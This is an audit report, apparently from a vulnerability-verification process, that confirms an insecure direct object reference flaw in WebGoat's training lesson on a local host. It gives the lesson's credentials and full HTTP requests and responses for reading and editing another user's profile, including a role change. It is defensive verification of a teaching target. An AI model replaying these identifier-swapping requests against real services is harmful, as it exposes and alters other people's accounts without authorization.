# H4 Independent Audit — IDOR on WebGoat profile endpoints

**Hypothesis:** IDOR lesson profile endpoints accept an object identifier and return/edit another user's profile without an authorization check binding the resource to the authenticated subject.

**Auditor method:** Independent reproduction from claim + source (`IDORLogin.java`, `IDORViewOtherProfile.java`, `UserProfile.java`, `IDOREditOtherProfile.java`). Did not consult verifier evidence (`H4.md`).

**Target:** `http://localhost:8280/WebGoat`  
**Date:** 2026-08-02  
**Class:** idor  
**Location:** lessons/idor (`/IDOR/profile/{userId}`)

---

## Source basis (independent)

From `IDORLogin.java` (lesson account store):

| username | password | userId |
|----------|----------|--------|
| tom      | cat      | 2342384 |
| bill     | buffalo  | 2342388 |

Login only succeeds for `tom`/`cat` and stores `idor-authenticated-as` / `idor-authenticated-user-id` in the lesson session.

From `IDORViewOtherProfile.java` `GET /IDOR/profile/{userId}`:

- Requires session auth as `tom`.
- If path `userId` **≠** authenticated user id, it loads `new UserProfile(userId)` and returns that profile.
- Comment in source: *"secure code would ensure there was a horizontal access control check prior to dishing up the requested profile"* — none is present beyond the lesson success gate that the other id is Bill's known id.

From `IDOREditOtherProfile.java` `PUT /IDOR/profile/{userId}`:

- Accepts client-supplied path id + body; applies color/role changes to the other profile with no subject–resource ownership check.

---

## Live reproduction steps

1. Registered WebGoat user `audh412667` / `password` and established `JSESSIONID` session.
2. `POST /WebGoat/IDOR/login` as lesson user **tom / cat**.
3. Baseline: `GET /WebGoat/IDOR/profile` → Tom's own profile.
4. Attack: `GET /WebGoat/IDOR/profile/2342388` while still session-authed as Tom → **Bill's** profile data returned.
5. Attack (write): `PUT /WebGoat/IDOR/profile/2342388` with modified fields → **Bill's** profile accepted for edit.

### 1) Lesson login as Tom

```http
POST /WebGoat/IDOR/login
Content-Type: application/x-www-form-urlencoded

username=tom&password=cat
```

**Response (HTTP 200):**

```json
{
  "lessonCompleted" : true,
  "feedback" : "You are now logged in as tom. Please proceed.",
  "assignment" : "IDORLogin",
  "attemptWasMade" : true
}
```

### 2) Baseline — own profile (no path id)

```http
GET /WebGoat/IDOR/profile
Accept: application/json
```

**Response (HTTP 200):**

```json
{
  "role" : 3,
  "color" : "yellow",
  "size" : "small",
  "name" : "Tom Cat",
  "userId" : "2342384"
}
```

### 3) IDOR read — other user's id (Bill = 2342388)

```http
GET /WebGoat/IDOR/profile/2342388
Accept: application/json
```

Authenticated subject: Tom (`2342384`). Requested resource: Bill (`2342388`).

**Response (HTTP 200):**

```json
{
  "lessonCompleted" : true,
  "feedback" : "Well done, you found someone else's profile",
  "output" : "{role=3, color=brown, size=large, name=Buffalo Bill, userId=2342388}",
  "assignment" : "IDORViewOtherProfile",
  "attemptWasMade" : true
}
```

**Success criterion met:** Another user's profile fields (name, color, size, userId, role) are returned to a session that is only authenticated as Tom. No ownership/authorization binding prevented access.

Control observation: `GET /IDOR/profile/2342384` (own id on the same path) does **not** return the profile via that assignment endpoint; the other-id path is what discloses foreign data — classic IDOR via mutable object reference.

### 4) IDOR write — edit other user's profile

```http
PUT /WebGoat/IDOR/profile/2342388
Content-Type: application/json

{"userId":"2342388","name":"Buffalo Bill","color":"red","size":"large","role":1}
```

**Response (HTTP 200):**

```json
{
  "lessonCompleted" : true,
  "feedback" : "Well done, you have modified someone else's profile (as displayed below)",
  "output" : "{role=1, color=red, size=large, name=Buffalo Bill, userId=2342388}",
  "assignment" : "IDOREditOtherProfile",
  "attemptWasMade" : true
}
```

**Success criterion met:** Tom can modify Bill's profile attributes (role escalated to 1, color to red) by supplying Bill's object id.

---

## Verdict

**audited-confirmed**

Independent live reproduction shows broken object-level authorization on:

- `GET /WebGoat/IDOR/profile/{userId}` — horizontal IDOR (read)
- `PUT /WebGoat/IDOR/profile/{userId}` — horizontal IDOR (write)

Resource selection is driven solely by a client-controlled identifier; the authenticated lesson subject (Tom / `2342384`) is not bound to that resource for authorization.
